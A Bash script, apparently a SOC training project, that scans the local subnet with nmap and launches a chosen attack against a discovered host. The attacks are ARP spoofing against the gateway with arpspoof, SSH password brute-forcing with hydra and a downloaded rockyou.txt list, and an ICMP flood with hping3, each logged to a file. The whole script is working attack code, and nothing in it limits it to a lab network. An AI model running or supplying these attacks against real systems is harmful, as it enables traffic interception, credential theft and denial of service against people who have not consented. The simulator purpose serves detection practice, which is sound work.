#!/bin/bash
# Author: Efrat Yifrach
# Description: Controlled SOC Attack & Detection Simulator (ARP Spoofing, Brute Force & ICMP DoS)


# Write the type of attack and target IP to the log file with timestamp
write_log() {
	log_path="/var/log/soc_attack.log"
	sudo chmod a+w /var/log/soc_attack.log
    timestamp=$(date)
    echo "$timestamp - Attack: $attack_choice | Target: $target_ip" >> "$log_path"
    echo
    echo "[*] Attack logged in $log_path"
}


# ARP Spoofing attack using Arpspoof
attack_arp_spoofing() {
	choose_target
	echo
	echo "[*] ARP Spoofing on target $target_ip..."
	gateway_ip=$(ip route | grep default | awk '{print $3}')
	network_interface=$(ip route | grep default | awk '{print $5}')
	echo
	sudo arpspoof -i $network_interface -t $target_ip $gateway_ip 2>&1 | tee -a /var/log/soc_attack.log
	echo "[*] ARP Spoofing complete." | tee -a /var/log/soc_attack.log
	echo
	write_log
	}

# Brute Force attack using Hydra
attack_brute_force() {
	choose_target
	# Checks if the passwords list "rockyou.txt" exists, if not downloads it
	if [ ! -e "./rockyou.txt" ]; then
	echo
    echo "[*] rockyou.txt not found, downloading..."
    wget -q https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt -O ./rockyou.txt
    fi
	echo
	read -p "Enter the username of the target machine: " username
	echo
	echo "[*] Brute Force attack on target $target_ip..."
	echo
	sudo hydra -l $username -P ./rockyou.txt ssh://$target_ip | tee -a /var/log/soc_attack.log
	echo
	echo "[*] Brute Force complete." | tee -a /var/log/soc_attack.log
	write_log
	}

# DoS attack using hping3
attack_dos() {
	choose_target
	echo "[*] DoS attack on target $target_ip..."
	echo
	sudo hping3 --flood --icmp $target_ip | tee -a /var/log/soc_attack.log
	echo
	echo "[*] DoS complete." | tee -a /var/log/soc_attack.log
	write_log
	}
	
	
# Displays the available addresses and asks the user to choose a target
choose_target() {
    echo
    echo "_____ Available Target IPs _______"
    echo
    # Loop through IP list and display with index
    i=1
    for ip in $ip_list; do
        echo "$i) $ip"
        ((i++))
    done

    echo "r) Choose a random target"
    echo "________________________________"
    echo

    read -p "Enter the target number or 'r' for random: " target_choice
    echo

    if [[ "$target_choice" == "r" ]]; then
        target_ip=$(echo "$ip_list" | shuf -n 1)
        echo "[*] Chosen random target: $target_ip"
    # Check if the target choice is a valid number within the available IP range
    elif [[ "$target_choice" -ge 1 && "$target_choice" -le $((i-1)) ]]; then
    target_ip=$(echo "$ip_list" | tr ' ' '\n' | sed -n "${target_choice}p")
    echo "[*] Target selected: $target_ip"
else
    echo "[!] Invalid input. Exiting."
    exit 
fi

}



# Displays all available attacks and asks the user to select an attack
choose_attack() {
	sleep 2
    echo 
    echo "_____ Available Attacks _______"
    echo
    echo "1) ARP Spoofing - A technique where an attacker sends fake ARP messages to trick devices into sending traffic through the attacker, allowing interception or manipulation."
    echo
    echo "2) Brute Force - A method of trying many passwords or keys until the correct one is found, often used to crack login credentials."
    echo
    echo "3) DoS Attack - (Denial of Service) An attack that overwhelms a system or network with traffic to make it slow or completely unavailable to users."
    echo
    echo "r) Choose a random attack"
    echo "________________________________"
    echo
    read -p "Enter the attack number to execute (1-3) or 'r' for random: " attack_choice
    echo
    
     if [[ "$attack_choice" == "r" ]]; then
        attack_choice=$(( (RANDOM % 3) + 1 ))
        echo "[*] Randomly selected attack number: $attack_choice"
        echo
    fi

    case $attack_choice in
        1)
            echo "[*] You chose ARP Spoofing attack"
            attack_choice="ARP Spoofing"
            attack_arp_spoofing
            ;;
        2)
            echo "[*] You chose Brute Force attack"
            attack_choice="Brute Force"
            attack_brute_force
            ;;
        3)
            echo "[*] You chose DoS attack"
            attack_choice="DoS"
            attack_dos
            ;;
        *)
            echo "[!] Invalid choice. Exiting program."
            exit 
            ;;
    esac
    
}




# Scans the network using nmap to find all available IP addresses
scan_network() {
    
    subnet=$(ip route | grep kernel | awk '{print $1}')
    ip_list=$(nmap -sn $subnet | grep "Nmap scan report" | awk '{print $5}')
	
choose_attack
}

# Ensure script is run as root
function START()
{
	user=$(whoami)

	if [ "$user" == "root" ]
	then
		echo "[*] You are root, continuing..."
		echo
		scan_network
	else
		echo "[*] You are not root... exiting..."
		exit
	fi
	
}

# titel
figlet SOC ANALYST 
# call the first function
START
